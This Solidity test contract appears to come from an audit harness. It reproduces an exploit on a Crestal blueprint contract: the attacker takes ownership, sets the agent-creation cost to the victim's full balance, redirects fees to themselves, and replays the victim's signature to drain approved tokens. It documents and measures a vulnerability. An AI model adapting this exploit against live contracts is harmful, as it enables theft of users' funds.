// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L09b1_r3 is ExhibitHarness {
    address internal attacker = address(0xB0B);
    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant DRAIN = 1000e18;
    bytes32 internal constant PROJECT_ID = keccak256("exploit-project-l04");
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "https://app.crestal.network";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup(victim);
        bytes memory sig = _sign();
        _attack(sig);

        uint256 victimLoss = DRAIN - mockToken.balanceOf(victim);
        uint256 attackerGain = mockToken.balanceOf(attacker);

        _impact("drained_amount", victimLoss);
        _impact("attacker_gain", attackerGain);

        assertEq(victimLoss, DRAIN, "victim not fully drained");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not zero");
        assertEq(attackerGain, DRAIN, "attacker not paid inflated cost");
        assertEq(mockToken.balanceOf(address(0xFEE)), 0, "legit fee wallet paid");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(address(0xFEE));

        mockToken.mint(victim, DRAIN);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attack(bytes memory sig) private {
        blueprint.transferOwnership(attacker);

        vm.startPrank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), DRAIN);
        blueprint.setFeeCollectionWalletAddress(attacker);
        blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
        vm.stopPrank();
    }
}
